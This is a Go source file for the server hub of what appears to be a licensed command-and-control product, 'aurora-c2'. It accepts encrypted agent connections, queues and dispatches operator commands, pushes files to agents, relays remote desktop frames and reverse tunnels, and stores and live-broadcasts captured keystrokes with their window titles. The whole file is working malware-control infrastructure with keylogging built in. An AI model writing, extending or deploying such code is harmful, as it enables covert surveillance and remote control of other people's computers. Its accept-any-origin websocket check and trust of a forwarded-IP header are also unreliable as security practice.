// Package hub owns live agent connections, command dispatch, artifact
// transfers, operator event fan-out, live desktop sessions and reverse
// tunnels.
package hub

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log/slog"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"sync"
	"time"

	"github.com/gorilla/websocket"

	"aurora-c2/pkg/ids"
	"aurora-c2/pkg/protocol"
	"aurora-c2/pkg/secure"
	"aurora-c2/server/internal/store"
)

var (
	// ErrAgentOffline is returned when an online-only operation targets a
	// disconnected agent.
	ErrAgentOffline = errors.New("agent offline")
	// ErrTimeout is returned when an RPC does not complete in time.
	ErrTimeout = errors.New("command timed out")
)

const (
	maxAgentFrameBytes = 64 << 20
	writeWait          = 15 * time.Second
	pongWait           = 75 * time.Second
	pingPeriod         = 20 * time.Second
)

// agentIDPattern keeps agent IDs safe to use as directory names.
var agentIDPattern = regexp.MustCompile(`^[A-Za-z0-9_-]{8,80}$`)

type Hub struct {
	store   *store.Store
	log     *slog.Logger
	dataDir string

	mu      sync.RWMutex
	conns   map[string]*agentConn
	waiters map[string]*waiter

	opsMu sync.Mutex
	ops   map[*opsClient]struct{}

	liveMu sync.RWMutex
	live   map[string]*liveSession

	transfers *TransferManager
	proxy     *ProxyManager
}

type waiter struct {
	ch      chan *protocol.Result
	agentID string
}

type agentConn struct {
	hub        *Hub
	id         string
	customerID string
	cipher     *secure.Cipher
	ws         *websocket.Conn
	send       chan []byte
	closed     chan struct{}
	closeOnce  sync.Once
	superseded bool // guarded by hub.mu
}

// New builds the hub and prepares its data directories.
func New(st *store.Store, log *slog.Logger, dataDir, proxyBind string, proxyPortMin, proxyPortMax int) (*Hub, error) {
	abs, err := filepath.Abs(dataDir)
	if err != nil {
		return nil, err
	}
	h := &Hub{
		store:   st,
		log:     log,
		dataDir: abs,
		conns:   map[string]*agentConn{},
		waiters: map[string]*waiter{},
		ops:     map[*opsClient]struct{}{},
		live:    map[string]*liveSession{},
	}
	for _, d := range []string{h.dataDir, filepath.Join(h.dataDir, "artifacts"), filepath.Join(h.dataDir, "builds"), filepath.Join(h.dataDir, "tmp")} {
		if err := os.MkdirAll(d, 0o750); err != nil {
			return nil, fmt.Errorf("create data dir %s: %w", d, err)
		}
	}
	// Remove partial transfers left over from a previous process.
	_ = os.RemoveAll(filepath.Join(h.dataDir, "tmp"))
	_ = os.MkdirAll(filepath.Join(h.dataDir, "tmp"), 0o750)

	h.transfers = newTransferManager(h)
	h.proxy = newProxyManager(h, proxyBind, proxyPortMin, proxyPortMax)
	return h, nil
}

// DataDir returns the absolute data directory.
func (h *Hub) DataDir() string { return h.dataDir }

// IsOnline reports whether an agent currently has a live connection.
func (h *Hub) IsOnline(agentID string) bool { return h.connection(agentID) != nil }

func (h *Hub) connection(agentID string) *agentConn {
	h.mu.RLock()
	defer h.mu.RUnlock()
	return h.conns[agentID]
}

// AgentCount reports the number of live agent connections.
func (h *Hub) AgentCount() int {
	h.mu.RLock()
	defer h.mu.RUnlock()
	return len(h.conns)
}

// ---------------------------------------------------------------- agent WS

// HandleAgentWS upgrades an agent connection, runs the enrollment handshake
// and serves the connection until it drops.
func (h *Hub) HandleAgentWS(w http.ResponseWriter, r *http.Request) {
	up := websocket.Upgrader{
		ReadBufferSize:  32 * 1024,
		WriteBufferSize: 32 * 1024,
		CheckOrigin:     func(*http.Request) bool { return true },
	}
	ws, err := up.Upgrade(w, r, nil)
	if err != nil {
		h.log.Warn("agent websocket upgrade failed", "err", err)
		return
	}
	ws.SetReadLimit(maxAgentFrameBytes)
	_ = ws.SetReadDeadline(time.Now().Add(20 * time.Second))

	mt, data, err := ws.ReadMessage()
	if err != nil {
		h.log.Warn("agent hello read failed", "err", err, "remote", r.RemoteAddr)
		_ = ws.Close()
		return
	}
	if mt != websocket.TextMessage {
		sendPreHandshakeError(ws, "handshake must be text")
		return
	}
	var env protocol.Envelope
	if err := json.Unmarshal(data, &env); err != nil || env.Type != protocol.TypeHello {
		sendPreHandshakeError(ws, "expected hello frame")
		return
	}
	var hello protocol.Hello
	if err := json.Unmarshal(env.Payload, &hello); err != nil {
		sendPreHandshakeError(ws, "invalid hello payload")
		return
	}
	hello.AgentID = strings.TrimSpace(hello.AgentID)
	if !agentIDPattern.MatchString(hello.AgentID) || !validHelloText(&hello) {
		sendPreHandshakeError(ws, "invalid agent identity or license key")
		return
	}

	ip := clientIP(r)
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	agent, _, err := h.store.BindAgent(ctx, hello, ip)
	cancel()
	if err != nil {
		h.log.Warn("agent enrollment rejected", "agent", hello.AgentID, "err", err)
		sendPreHandshakeError(ws, enrollmentErrorString(err))
		return
	}
	cipher, err := secure.NewFromLicense(hello.LicenseKey)
	if err != nil {
		sendPreHandshakeError(ws, "enrollment failed")
		return
	}

	heartbeat := 15
	welcomePayload, err := protocol.NewEnvelope(protocol.TypeWelcome, "", protocol.Welcome{
		AgentID:      hello.AgentID,
		HeartbeatSec: heartbeat,
		ServerTime:   time.Now().UnixMilli(),
	})
	if err == nil {
		if raw, mErr := welcomePayload.Marshal(); mErr == nil {
			_ = ws.SetWriteDeadline(time.Now().Add(10 * time.Second))
			_ = ws.WriteMessage(websocket.BinaryMessage, cipher.Seal(raw))
		}
	}

	conn := &agentConn{
		hub:        h,
		id:         hello.AgentID,
		customerID: agent.CustomerID,
		cipher:     cipher,
		ws:         ws,
		send:       make(chan []byte, 2048),
		closed:     make(chan struct{}),
	}
	h.register(conn)

	h.Broadcast(agent.CustomerID, map[string]any{"type": "agent.online", "agent": agent})
	h.log.Info("agent online", "agent", agent.ID, "host", agent.Hostname, "user", agent.Username, "ip", ip, "version", agent.Version)

	// Deliver commands that were queued while the agent was offline.
	go h.flushQueued(conn)

	conn.readLoop()
	h.cleanup(conn)
}

func validHelloText(h *protocol.Hello) bool {
	if h.LicenseKey == "" || len(h.LicenseKey) > 200 {
		return false
	}
	for _, v := range []string{h.Name, h.Hostname, h.Username, h.OS, h.Arch, h.Version} {
		if len(v) > 256 {
			return false
		}
	}
	if len(h.Capabilities) > 64 {
		return false
	}
	for _, c := range h.Capabilities {
		if len(c) > 64 {
			return false
		}
	}
	return true
}

func enrollmentErrorString(err error) string {
	switch {
	case errors.Is(err, store.ErrNotFound):
		return "invalid license key"
	case errors.Is(err, store.ErrLicenseRevoked):
		return "license has been revoked"
	case errors.Is(err, store.ErrLicenseExpired):
		return "license has expired"
	case errors.Is(err, store.ErrAgentLimit):
		return "license agent limit reached"
	case errors.Is(err, store.ErrAgentBound):
		return "agent is bound to a different license"
	default:
		return "enrollment failed"
	}
}

func sendPreHandshakeError(ws *websocket.Conn, msg string) {
	env, _ := protocol.NewEnvelope(protocol.TypeError, "", protocol.ErrorMessage{Message: msg})
	if raw, err := env.Marshal(); err == nil {
		_ = ws.SetWriteDeadline(time.Now().Add(5 * time.Second))
		_ = ws.WriteMessage(websocket.TextMessage, raw)
	}
	_ = ws.Close()
}

func clientIP(r *http.Request) string {
	if xff := r.Header.Get("X-Forwarded-For"); xff != "" {
		first := strings.TrimSpace(strings.Split(xff, ",")[0])
		if first != "" {
			return first
		}
	}
	if real := strings.TrimSpace(r.Header.Get("X-Real-IP")); real != "" {
		return real
	}
	host, _, err := net.SplitHostPort(r.RemoteAddr)
	if err == nil {
		return host
	}
	return r.RemoteAddr
}

func (h *Hub) register(c *agentConn) {
	// Detach an older session first so new commands cannot be sent to the
	// session that is about to be closed. Failing the old session's in-flight
	// commands here (rather than letting the superseded cleanup skip them)
	// keeps the command history and RPC waiters consistent after an agent
	// reconnects while its previous socket is still open.
	h.mu.Lock()
	old := h.conns[c.id]
	if old != nil {
		old.superseded = true
		delete(h.conns, c.id)
	}
	h.mu.Unlock()

	if old != nil {
		h.log.Info("replacing existing agent connection", "agent", c.id)
		h.failWaiters(c.id, "agent reconnected")
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		ids, err := h.store.FailInFlight(ctx, c.id, "agent reconnected")
		cancel()
		if err != nil {
			h.log.Warn("fail in-flight commands on reconnect failed", "agent", c.id, "err", err)
		} else if len(ids) > 0 {
			h.Broadcast(c.customerID, map[string]any{"type": "commands.changed", "agentId": c.id})
		}
		h.closeLiveForAgent(c.id)
		h.proxy.CleanupAgent(c.id)
		h.transfers.CleanupAgent(c.id)
		old.close(4001, "replaced by newer connection")
	}

	h.mu.Lock()
	h.conns[c.id] = c
	h.mu.Unlock()
	go c.writeLoop()
	go c.pingLoop()
}

func (h *Hub) flushQueued(c *agentConn) {
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	cmds, err := h.store.ListQueuedCommands(ctx, c.id, 200)
	if err != nil {
		h.log.Warn("list queued commands failed", "agent", c.id, "err", err)
		return
	}
	if len(cmds) == 0 {
		return
	}
	for i := range cmds {
		cmd := &cmds[i]
		if err := c.sendStoredCommand(cmd); err != nil {
			_ = h.store.CompleteCommand(ctx, cmd.ID, "error", "", "agent connection lost before delivery", nil)
			continue
		}
		_ = h.store.SetCommandSent(ctx, cmd.ID)
	}
	if len(cmds) > 0 {
		h.Broadcast(c.customerID, map[string]any{"type": "commands.changed", "agentId": c.id})
	}
}

func (h *Hub) cleanup(c *agentConn) {
	c.close(1000, "")
	h.mu.Lock()
	current := h.conns[c.id]
	if current == c {
		delete(h.conns, c.id)
	}
	superseded := c.superseded
	h.mu.Unlock()

	if superseded || current != c {
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()

	h.failWaiters(c.id, "agent disconnected")
	if ids, err := h.store.FailInFlight(ctx, c.id, "agent disconnected"); err != nil {
		h.log.Warn("fail in-flight commands failed", "agent", c.id, "err", err)
	} else if len(ids) > 0 {
		h.Broadcast(c.customerID, map[string]any{"type": "commands.changed", "agentId": c.id})
	}
	if err := h.store.SetAgentOffline(ctx, c.id); err != nil {
		h.log.Warn("set agent offline failed", "agent", c.id, "err", err)
	}
	h.Broadcast(c.customerID, map[string]any{"type": "agent.offline", "agentId": c.id})
	h.closeLiveForAgent(c.id)
	h.proxy.CleanupAgent(c.id)
	h.transfers.CleanupAgent(c.id)
	h.log.Info("agent offline", "agent", c.id)
}

func (c *agentConn) sendStoredCommand(cmd *store.Command) error {
	args := json.RawMessage(cmd.Args)
	if len(args) == 0 {
		args = json.RawMessage("{}")
	}
	payload := protocol.Command{Type: cmd.Type, Args: args}
	env, err := protocol.NewEnvelope(protocol.TypeCommand, cmd.ID, payload)
	if err != nil {
		return err
	}
	raw, err := env.Marshal()
	if err != nil {
		return err
	}
	return c.enqueue(raw)
}

func (c *agentConn) enqueue(raw []byte) error {
	select {
	case <-c.closed:
		return errors.New("connection closed")
	default:
	}
	select {
	case c.send <- raw:
		return nil
	case <-c.closed:
		return errors.New("connection closed")
	case <-time.After(10 * time.Second):
		return errors.New("send buffer full")
	}
}

func (c *agentConn) writeLoop() {
	for {
		select {
		case <-c.closed:
			return
		case raw := <-c.send:
			frame := c.cipher.Seal(raw)
			_ = c.ws.SetWriteDeadline(time.Now().Add(writeWait))
			if err := c.ws.WriteMessage(websocket.BinaryMessage, frame); err != nil {
				c.close(1011, "write failed")
				return
			}
		}
	}
}

func (c *agentConn) pingLoop() {
	ticker := time.NewTicker(pingPeriod)
	defer ticker.Stop()
	for {
		select {
		case <-c.closed:
			return
		case <-ticker.C:
			if err := c.ws.WriteControl(websocket.PingMessage, nil, time.Now().Add(10*time.Second)); err != nil {
				c.close(1001, "ping failed")
				return
			}
		}
	}
}

func (c *agentConn) close(code int, reason string) {
	c.closeOnce.Do(func() {
		close(c.closed)
		_ = c.ws.WriteControl(websocket.CloseMessage, websocket.FormatCloseMessage(code, reason), time.Now().Add(2*time.Second))
		_ = c.ws.Close()
	})
}

func (c *agentConn) readLoop() {
	c.ws.SetPongHandler(func(string) error {
		_ = c.ws.SetReadDeadline(time.Now().Add(pongWait))
		return nil
	})
	c.ws.SetPingHandler(func(appData string) error {
		_ = c.ws.SetReadDeadline(time.Now().Add(pongWait))
		return c.ws.WriteControl(websocket.PongMessage, []byte(appData), time.Now().Add(writeWait))
	})
	for {
		_ = c.ws.SetReadDeadline(time.Now().Add(pongWait))
		mt, data, err := c.ws.ReadMessage()
		if err != nil {
			return
		}
		if mt != websocket.BinaryMessage {
			continue
		}
		plain, err := c.cipher.Open(data)
		if err != nil {
			c.hub.log.Warn("agent frame authentication failed", "agent", c.id, "err", err)
			return
		}
		var env protocol.Envelope
		if err := json.Unmarshal(plain, &env); err != nil {
			continue
		}
		switch env.Type {
		case protocol.TypeResult:
			c.hub.handleResult(c, &env)
		case protocol.TypeHeartbeat:
			ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
			_ = c.hub.store.TouchAgent(ctx, c.id)
			cancel()
		case protocol.TypeEvent:
			c.hub.handleEvent(c, &env)
		default:
			c.hub.log.Debug("ignored agent frame", "agent", c.id, "type", env.Type)
		}
	}
}

// ---------------------------------------------------------------- commands

// IssueCommand creates a command row and sends it immediately when the agent
// is online. With queue=true the command is retained for an offline agent.
func (h *Hub) IssueCommand(ctx context.Context, agent *store.Agent, user *store.User, typ string, args any, queue bool) (*store.Command, error) {
	conn := h.connection(agent.ID)
	if conn == nil && !queue {
		return nil, ErrAgentOffline
	}
	argsRaw := json.RawMessage("{}")
	if args != nil {
		b, err := json.Marshal(args)
		if err != nil {
			return nil, fmt.Errorf("marshal command args: %w", err)
		}
		argsRaw = b
	}
	cmd := &store.Command{
		ID:        ids.New(),
		AgentID:   agent.ID,
		Type:      typ,
		Args:      argsRaw,
		Status:    "queued",
		CreatedAt: time.Now(),
	}
	if user != nil {
		cmd.OperatorID = user.ID
		cmd.OperatorEmail = user.Email
	}
	if err := h.store.CreateCommand(ctx, cmd); err != nil {
		return nil, err
	}
	if conn != nil {
		if err := conn.sendStoredCommand(cmd); err != nil {
			_ = h.store.CompleteCommand(ctx, cmd.ID, "error", "", "send failed: "+err.Error(), nil)
			return h.store.GetCommand(ctx, cmd.ID)
		}
		_ = h.store.SetCommandSent(ctx, cmd.ID)
		h.Broadcast(agent.CustomerID, map[string]any{"type": "commands.changed", "agentId": agent.ID, "commandId": cmd.ID})
	}
	updated, err := h.store.GetCommand(ctx, cmd.ID)
	if err != nil {
		return cmd, nil
	}
	return updated, nil
}

// RPC issues an online command and waits for the agent's result.
func (h *Hub) RPC(ctx context.Context, agent *store.Agent, user *store.User, typ string, args any, timeout time.Duration) (*protocol.Result, *store.Command, error) {
	conn := h.connection(agent.ID)
	if conn == nil {
		return nil, nil, ErrAgentOffline
	}
	argsRaw := json.RawMessage("{}")
	if args != nil {
		b, err := json.Marshal(args)
		if err != nil {
			return nil, nil, fmt.Errorf("marshal command args: %w", err)
		}
		argsRaw = b
	}
	cmd := &store.Command{
		ID:        ids.New(),
		AgentID:   agent.ID,
		Type:      typ,
		Args:      argsRaw,
		Status:    "queued",
		CreatedAt: time.Now(),
	}
	if user != nil {
		cmd.OperatorID = user.ID
		cmd.OperatorEmail = user.Email
	}
	if err := h.store.CreateCommand(ctx, cmd); err != nil {
		return nil, nil, err
	}
	w := h.addWaiter(cmd.ID, agent.ID)
	defer h.removeWaiter(cmd.ID, w)
	if err := conn.sendStoredCommand(cmd); err != nil {
		_ = h.store.CompleteCommand(ctx, cmd.ID, "error", "", "send failed: "+err.Error(), nil)
		return nil, cmd, err
	}
	_ = h.store.SetCommandSent(ctx, cmd.ID)

	timer := time.NewTimer(timeout)
	defer timer.Stop()
	select {
	case res := <-w.ch:
		updated, err := h.store.GetCommand(ctx, cmd.ID)
		if err == nil {
			return res, updated, nil
		}
		return res, cmd, nil
	case <-timer.C:
		return nil, cmd, ErrTimeout
	case <-ctx.Done():
		return nil, cmd, ctx.Err()
	}
}

func (h *Hub) addWaiter(commandID, agentID string) *waiter {
	w := &waiter{ch: make(chan *protocol.Result, 1), agentID: agentID}
	h.mu.Lock()
	h.waiters[commandID] = w
	h.mu.Unlock()
	return w
}

func (h *Hub) removeWaiter(commandID string, w *waiter) {
	h.mu.Lock()
	if h.waiters[commandID] == w {
		delete(h.waiters, commandID)
	}
	h.mu.Unlock()
}

func (h *Hub) finishWaiter(commandID, agentID string, res *protocol.Result) {
	h.mu.Lock()
	w := h.waiters[commandID]
	if w != nil && w.agentID == agentID {
		delete(h.waiters, commandID)
	} else {
		w = nil
	}
	h.mu.Unlock()
	if w != nil {
		select {
		case w.ch <- res:
		default:
		}
	}
}

func (h *Hub) failWaiters(agentID, reason string) {
	h.mu.Lock()
	var failed []*waiter
	for id, w := range h.waiters {
		if w.agentID == agentID {
			failed = append(failed, w)
			delete(h.waiters, id)
		}
	}
	h.mu.Unlock()
	for _, w := range failed {
		select {
		case w.ch <- &protocol.Result{Status: "error", Error: reason}:
		default:
		}
	}
}

func (h *Hub) handleResult(c *agentConn, env *protocol.Envelope) {
	var res protocol.Result
	if err := json.Unmarshal(env.Payload, &res); err != nil {
		h.log.Warn("invalid result payload", "agent", c.id, "err", err)
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()

	cmd, err := h.store.GetCommand(ctx, env.ID)
	if err == nil {
		if cmd.AgentID != c.id {
			h.log.Warn("ignoring result for command owned by another agent", "agent", c.id, "command", env.ID)
			return
		}
		status := "error"
		if res.Status == "ok" {
			status = "done"
		}
		if err := h.store.CompleteCommand(ctx, env.ID, status, res.Output, res.Error, env.Payload); err != nil {
			h.log.Warn("complete command failed", "command", env.ID, "err", err)
		}
		h.finishWaiter(env.ID, c.id, &res)
		if updated, gErr := h.store.GetCommand(ctx, env.ID); gErr == nil {
			h.Broadcast(c.customerID, map[string]any{"type": "command", "agentId": c.id, "command": updated})
		} else {
			h.Broadcast(c.customerID, map[string]any{"type": "commands.changed", "agentId": c.id, "commandId": env.ID})
		}
		return
	}
	// No command row: this is an ephemeral command (display control, input,
	// tunnel data, ...). Deliver to any waiter just in case.
	if !errors.Is(err, store.ErrNotFound) {
		h.log.Warn("lookup command failed", "command", env.ID, "err", err)
	}
	h.finishWaiter(env.ID, c.id, &res)
}

func (h *Hub) handleEvent(c *agentConn, env *protocol.Envelope) {
	var ev protocol.Event
	if err := json.Unmarshal(env.Payload, &ev); err != nil {
		return
	}
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	switch ev.Kind {
	case protocol.EvTransferChunk, protocol.EvTransferComplete:
		h.transfers.Handle(c, &ev)
	case protocol.EvDisplayFrame:
		h.handleDisplayFrame(c, &ev)
	case protocol.EvKeylog:
		batch, err := protocol.Decode[protocol.KeylogBatch](ev.Data)
		if err != nil {
			return
		}
		inputs := make([]store.KeylogInput, 0, len(batch.Keys))
		for _, k := range batch.Keys {
			inputs = append(inputs, store.KeylogInput{VK: k.VK, Key: k.Key, Text: k.Text, Window: k.Window, TS: k.TS})
		}
		if err := h.store.InsertKeylogs(ctx, c.id, inputs); err != nil {
			h.log.Warn("insert keylogs failed", "agent", c.id, "err", err)
			return
		}
		h.Broadcast(c.customerID, map[string]any{"type": "keylog", "agentId": c.id, "keys": batch.Keys})
	case protocol.EvTunnelOpened, protocol.EvTunnelData, protocol.EvTunnelClose:
		h.proxy.HandleEvent(c, &ev)
	case protocol.EvNotice:
		var msg struct {
			Message string `json:"message"`
		}
		_ = json.Unmarshal(ev.Data, &msg)
		h.Broadcast(c.customerID, map[string]any{"type": "notice", "agentId": c.id, "message": msg.Message})
	default:
		h.log.Debug("ignored agent event", "agent", c.id, "kind", ev.Kind)
	}
}

// sendEphemeral transmits a command that is not persisted in the command
// table (input events, tunnel data, display control).
func (h *Hub) sendEphemeral(c *agentConn, typ string, args any, noReply bool) (string, error) {
	id := ids.New()
	argsRaw := json.RawMessage(nil)
	if args != nil {
		b, err := json.Marshal(args)
		if err != nil {
			return "", err
		}
		argsRaw = b
	}
	payload := protocol.Command{Type: typ, Args: argsRaw, NoReply: noReply}
	env, err := protocol.NewEnvelope(protocol.TypeCommand, id, payload)
	if err != nil {
		return "", err
	}
	raw, err := env.Marshal()
	if err != nil {
		return "", err
	}
	if err := c.enqueue(raw); err != nil {
		return "", err
	}
	return id, nil
}

// ---------------------------------------------------------------- uploads

// UploadFile streams a local blob to the agent via chunked commands and waits
// for the agent's final result.
func (h *Hub) UploadFile(ctx context.Context, agent *store.Agent, user *store.User, destPath string, data []byte, timeout time.Duration) (*protocol.Result, *store.Command, error) {
	conn := h.connection(agent.ID)
	if conn == nil {
		return nil, nil, ErrAgentOffline
	}
	sum := sha256.Sum256(data)
	argsRaw, _ := json.Marshal(map[string]any{"path": destPath, "size": len(data), "sha256": hex.EncodeToString(sum[:])})
	cmd := &store.Command{
		ID:        ids.New(),
		AgentID:   agent.ID,
		Type:      "file.upload",
		Args:      argsRaw,
		Status:    "queued",
		CreatedAt: time.Now(),
	}
	if user != nil {
		cmd.OperatorID = user.ID
		cmd.OperatorEmail = user.Email
	}
	if err := h.store.CreateCommand(ctx, cmd); err != nil {
		return nil, nil, err
	}
	// This pseudo-command is never delivered as a standalone command. Mark it
	// sent immediately so a server crash during the upload cannot leave it
	// queued and have it replayed on the agent's next reconnect.
	if err := h.store.SetCommandSent(ctx, cmd.ID); err != nil {
		return nil, cmd, err
	}
	w := h.addWaiter(cmd.ID, agent.ID)
	defer h.removeWaiter(cmd.ID, w)

	shaHex := hex.EncodeToString(sum[:])
	if _, err := h.sendEphemeral(conn, protocol.CmdFileUploadBegin, protocol.FileUploadBegin{
		TransferID: cmd.ID, Path: destPath, Size: int64(len(data)), SHA256: shaHex,
	}, true); err != nil {
		_ = h.store.CompleteCommand(ctx, cmd.ID, "error", "", "upload start failed: "+err.Error(), nil)
		return nil, cmd, err
	}
	chunkSize := protocol.UploadChunkSize
	seq := 0
	for off := 0; off < len(data); off += chunkSize {
		end := off + chunkSize
		if end > len(data) {
			end = len(data)
		}
		if _, err := h.sendEphemeral(conn, protocol.CmdFileUploadChunk, protocol.FileUploadChunk{
			TransferID: cmd.ID, Seq: seq, Data: data[off:end],
		}, true); err != nil {
			_ = h.store.CompleteCommand(ctx, cmd.ID, "error", "", "upload stream failed: "+err.Error(), nil)
			return nil, cmd, err
		}
		seq++
	}
	if _, err := h.sendEphemeral(conn, protocol.CmdFileUploadEnd, protocol.FileUploadEnd{TransferID: cmd.ID}, false); err != nil {
		_ = h.store.CompleteCommand(ctx, cmd.ID, "error", "", "upload finalize failed: "+err.Error(), nil)
		return nil, cmd, err
	}

	timer := time.NewTimer(timeout)
	defer timer.Stop()
	select {
	case res := <-w.ch:
		updated, err := h.store.GetCommand(ctx, cmd.ID)
		if err == nil {
			return res, updated, nil
		}
		return res, cmd, nil
	case <-timer.C:
		return nil, cmd, ErrTimeout
	case <-ctx.Done():
		return nil, cmd, ctx.Err()
	}
}

// ---------------------------------------------------------------- control

// KickAgent closes an agent's live connection.
func (h *Hub) KickAgent(agentID, reason string) {
	if c := h.connection(agentID); c != nil {
		c.close(4001, reason)
	}
}

// KickLicense disconnects every connected agent bound to a license.
func (h *Hub) KickLicense(ctx context.Context, licenseID, reason string) {
	ids, err := h.store.ListAgentIDsByLicense(ctx, licenseID)
	if err != nil {
		return
	}
	for _, id := range ids {
		h.KickAgent(id, reason)
	}
}

// failAgent is used by the API after deleting an agent to force its live
// session down.
func (h *Hub) FailAgent(agentID, reason string) {
	h.KickAgent(agentID, reason)
}
